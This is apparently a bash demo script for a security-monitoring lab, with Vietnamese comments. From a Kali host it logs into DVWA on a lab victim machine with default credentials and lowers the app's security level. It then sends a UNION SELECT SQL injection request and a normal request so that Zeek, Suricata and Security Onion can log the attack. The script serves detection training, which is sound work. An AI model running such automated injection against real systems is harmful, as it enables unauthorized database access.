#!/bin/bash
# =====================================================================
#  UC04 - DEMO SQL Injection vao DVWA
#  Chay TREN MAY KALI (ATK) 10.10.10.10  -->  VIC (Ubuntu22) 10.10.10.20
#  Chay:  bash demo_sqli_dvwa.sh
#  TIEN QUYET (lam 1 lan dau tren VIC qua trinh duyet):
#    1) Mo http://10.10.10.20/DVWA/setup.php -> bam "Create / Reset Database"
#    2) Dang nhap admin/password -> vao DVWA Security -> chon "Low" -> Submit
#  Neu chua lam buoc tren, script se dang nhap duoc nhung payload co the khong chay dung.
# =====================================================================
set -u
TARGET=10.10.10.20
BASE="http://${TARGET}/DVWA"
JAR=/tmp/uc04_cookies.txt
CYN='\e[1;36m'; YEL='\e[1;33m'; GRN='\e[1;32m'; RED='\e[1;31m'; NC='\e[0m'
say(){ echo -e "\n${CYN}==> $*${NC}"; }

clear
echo -e "${YEL}=====================================================${NC}"
echo -e "${YEL}  UC04 - DEMO SQL INJECTION vao DVWA${NC}"
echo -e "${YEL}  Kali 10.10.10.10  -->  VIC ${TARGET} (DVWA)${NC}"
echo -e "${YEL}=====================================================${NC}"
sleep 2
rm -f "$JAR"

say "Buoc 1/4 - Dang nhap DVWA (admin/password) de lay session + token"
LOGIN_PAGE=$(curl -s -c "$JAR" "${BASE}/login.php")
TOKEN=$(echo "$LOGIN_PAGE" | grep -oP "user_token' value='[a-f0-9]+" | grep -oP '[a-f0-9]{32}')
if [ -z "$TOKEN" ]; then
  echo -e "${RED}KHONG lay duoc user_token -> kiem tra DVWA da setup chua (xem TIEN QUYET o dau file).${NC}"
fi
curl -s -b "$JAR" -c "$JAR" -d "username=admin&password=password&Login=Login&user_token=${TOKEN}" \
  "${BASE}/login.php" -o /dev/null
sleep 1

say "Buoc 2/4 - Dat Security level = low (can cho SQLi mau o UC nay chay dung)"
SEC_PAGE=$(curl -s -b "$JAR" "${BASE}/security.php")
TOKEN2=$(echo "$SEC_PAGE" | grep -oP "user_token' value='[a-f0-9]+" | grep -oP '[a-f0-9]{32}')
curl -s -b "$JAR" -c "$JAR" -d "security=low&seclev_submit=Submit&user_token=${TOKEN2}" \
  "${BASE}/security.php" -o /dev/null
sleep 1

say "Buoc 3/4 - Request SQLi mau (SQLi attempt) - URI chua payload de Zeek/Suricata thay duoc"
echo -e "${YEL}curl .../vulnerabilities/sqli/?id=1'+UNION+SELECT+NULL,NULL--+-&Submit=Submit${NC}"
sleep 1
curl -s -b "$JAR" -G "${BASE}/vulnerabilities/sqli/" \
  --data-urlencode "id=1' UNION SELECT NULL,NULL-- -" --data-urlencode "Submit=Submit" \
  -o /tmp/uc04_sqli_response.html
echo "Response da luu /tmp/uc04_sqli_response.html - mo file nay de xem co du lieu/ loi DBMS tra ve khong."
sleep 2

say "Buoc 4/4 (doi chung) - Request binh thuong id=1 de so sanh, khong co payload"
curl -s -b "$JAR" -G "${BASE}/vulnerabilities/sqli/" \
  --data-urlencode "id=1" --data-urlencode "Submit=Submit" -o /tmp/uc04_normal_response.html
sleep 1

say "XONG phan SQL Injection."
echo -e "${GRN}Da gui 1 request binh thuong + 1 request co payload UNION SELECT toi DVWA tren VIC.${NC}"
echo -e "${GRN}Gio mo SOC Console https://10.10.1.2 de xem Security Onion ghi nhan http.log.${NC}"
